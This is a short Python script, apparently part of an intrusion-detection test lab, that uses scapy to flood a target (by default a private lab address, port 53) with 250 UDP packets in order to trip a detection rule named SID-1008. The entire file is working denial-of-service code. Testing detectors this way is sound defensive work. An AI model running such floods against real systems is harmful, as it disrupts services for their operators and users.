"""
attacks/udp_flood.py — inondation UDP (DoS) contre un service.
Usage : sudo python -m attacks.udp_flood 192.168.56.20 53
Déclenche SID-1008 (UDP-Flood) : seuil par défaut 150 paquets / 3s.
"""
import sys
from scapy.all import IP, UDP, send, conf

conf.verb = 0


def flood(target, port=53, count=250):
    print(f"[udp-flood] {count} paquets UDP vers {target}:{port}...")
    pkt = IP(dst=target) / UDP(dport=port) / (b"X" * 32)
    send(pkt, count=count, inter=0)
    print("[udp-flood] terminé")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 53
    flood(target, port)
